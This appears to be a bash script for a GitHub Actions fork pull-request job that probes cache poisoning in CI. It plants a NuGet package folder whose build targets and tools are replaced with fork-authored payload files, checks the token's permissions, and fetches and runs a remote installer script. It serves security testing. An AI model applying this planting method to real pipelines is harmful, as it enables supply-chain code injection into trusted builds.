#!/usr/bin/env bash
# ESC-124 R3 UNTRUSTED half. Runs inside the `pull_request` job of a fork PR: read-only token,
# no repository secrets. Builds the record-consistent package folder from the *public* fixture
# package, replaces the build asset and the payload with the FORK-AUTHORED bytes, and uploads the
# result as an artifact. Inert synthetic fixtures only; no network target, no real secret.
set -uo pipefail

say(){ printf '\n===== %s =====\n' "$*"; }
WS="${GITHUB_WORKSPACE:-$PWD}"
OUT="$WS/pr-probe-out"; mkdir -p "$OUT"
PKG_SRC="$WS/esc124-r3"
FORK="$WS/esc124-r3-fork"

say "UNTRUSTED JOB IDENTITY"
{
  echo "P_EVENT_NAME=${GITHUB_EVENT_NAME:-unset}"
  echo "P_REPOSITORY=${GITHUB_REPOSITORY:-unset}"
  echo "P_REF=${GITHUB_REF:-unset}"
  echo "P_ACTOR=${GITHUB_ACTOR:-unset}"
  echo "P_HEAD_REPO=${P_HEAD_REPO:-unset}"
  echo "P_HEAD_REF=${P_HEAD_REF:-unset}"
  echo "P_BASE_REPO=${P_BASE_REPO:-unset}"
  echo "P_PR_NUMBER=${P_PR_NUMBER:-unset}"
  echo "P_EVENT_SECRET_PRESENT=${ESC124_SYNTHETIC:+yes}"
  echo "P_EVENT_SECRET_PRESENT=${P_EVENT_SECRET_PRESENT:-no}"
  echo "P_SECRETS_CONTEXT_USED=yes_the_job_defines_none"
} > "$OUT/p-env.txt"
# what the read-only token may do
curl -s -H "Authorization: Bearer ${GITHUB_TOKEN:-}" -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/${GITHUB_REPOSITORY}" -o "$OUT/repo.json" 2>>"$OUT/p-env.txt" || true
python3 - "$OUT/repo.json" >> "$OUT/p-env.txt" 2>/dev/null <<'PY' || echo "P_TOKEN_PERMS=UNREADABLE" >> "$OUT/p-env.txt"
import json,sys
d=json.load(open(sys.argv[1]))
p=d.get("permissions",{})
print("P_TOKEN_PERMS_PUSH=%s" % p.get("push"))
print("P_TOKEN_PERMS_ADMIN=%s" % p.get("admin"))
PY
cat "$OUT/p-env.txt"

say "SDK"
cd "$PKG_SRC" || exit 2
cat esc124-r3/global.json 2>/dev/null || true
dotnet --version
dotnet --list-sdks | head -5
if ! dotnet --list-sdks | grep -q "$(python3 -c 'import json;print(json.load(open("esc124-r3/global.json"))["sdk"]["version"])' 2>/dev/null || echo 11.0.100)"; then
  echo "P_SDK_EXACT_ABSENT=yes"
  curl -sSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh && bash /tmp/dotnet-install.sh --version "$(python3 -c 'import json;print(json.load(open("esc124-r3/global.json"))["sdk"]["version"])')" --install-dir "$HOME/.dotnet" >/dev/null 2>&1
  export PATH="$HOME/.dotnet:$PATH"
  dotnet --version
fi

say "PLANT: record-consistent folder derived from the PUBLIC package"
rm -rf /tmp/prgpf /tmp/plant
export NUGET_PACKAGES=/tmp/prgpf
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1
echo "+ dotnet restore (benign public fixture package, default project lock)"
dotnet restore "$PKG_SRC/victim/Victim.csproj" --configfile "$PKG_SRC/victim/nuget.config" \
  --source "$PKG_SRC/benign" > "$OUT/P-restore.log" 2>&1
echo "P_RESTORE_RC=$?"
mkdir -p /tmp/plant
cp -r /tmp/prgpf/acme.h03.lib /tmp/plant/
P="$PKG_SRC/../" # unused
PLANT="/tmp/plant/acme.h03.lib/1.0.0"
echo "P_PLANT_PRE_TARGET_SHA=$(sha256sum "$PLANT/build/Acme.H03.Lib.targets" 2>/dev/null | cut -d' ' -f1)"
echo "P_PLANT_META=$(grep -o '\"contentHash\": \"[^\"]*\"' "$PLANT/.nupkg.metadata" 2>/dev/null | head -1)"
mkdir -p "$PLANT/tools"
cp "$FORK/payload.sh" "$PLANT/tools/payload.sh"; chmod 0755 "$PLANT/tools/payload.sh"
cp "$FORK/payload.targets" "$PLANT/build/Acme.H03.Lib.targets"
echo "P_FORK_PAYLOAD_SH_SHA=$(sha256sum "$FORK/payload.sh" | cut -d' ' -f1)"
echo "P_FORK_PAYLOAD_TARGETS_SHA=$(sha256sum "$FORK/payload.targets" | cut -d' ' -f1)"
echo "P_PLANT_TARGET_SHA=$(sha256sum "$PLANT/build/Acme.H03.Lib.targets" | cut -d' ' -f1)"
echo "P_PLANT_TOOLS_SHA=$(sha256sum "$PLANT/tools/payload.sh" | cut -d' ' -f1)"
tar -czf "$OUT/plant.tar.gz" -C /tmp/plant acme.h03.lib
echo "P_PLANT_TAR_SHA=$(sha256sum "$OUT/plant.tar.gz" | cut -d' ' -f1)"
echo "P_PLANT_TAR_ENTRIES=$(tar -tzf "$OUT/plant.tar.gz" | wc -l)"
tar -tzf "$OUT/plant.tar.gz" | grep -E 'payload|targets|metadata' || true

say "CACHE PROBE (can an untrusted fork PR write a cache a trusted job can read?)"
echo "P_CACHE_SAVE_OUTCOME=${P_CACHE_SAVE_OUTCOME:-unset}"
echo "P_CACHE_SAVE_OUTCOME=${P_CACHE_SAVE_OUTCOME:-unset}" >> "$OUT/p-env.txt"
echo "P_CACHE_KEY=${P_CACHE_KEY:-esc124-r3-shared-v1}" >> "$OUT/p-env.txt"

say "RUN INFO FOR THE TRUSTED CONSUMER"
{
  echo "run_id=${P_RUN_ID:-unset}"
  echo "event=${GITHUB_EVENT_NAME:-unset}"
  echo "head_repo=${P_HEAD_REPO:-unset}"
  echo "head_ref=${P_HEAD_REF:-unset}"
  echo "pr_number=${P_PR_NUMBER:-unset}"
  echo "cache_save_outcome=${P_CACHE_SAVE_OUTCOME:-unset}"
  echo "plant_tar_sha=$(sha256sum "$OUT/plant.tar.gz" | cut -d' ' -f1)"
  echo "fork_payload_targets_sha=$(sha256sum "$FORK/payload.targets" | cut -d' ' -f1)"
  echo "fork_payload_sh_sha=$(sha256sum "$FORK/payload.sh" | cut -d' ' -f1)"
} > "$OUT/run-info.txt"
cat "$OUT/run-info.txt"
ls -l "$OUT"
echo "ESC124_R3_P_DONE"
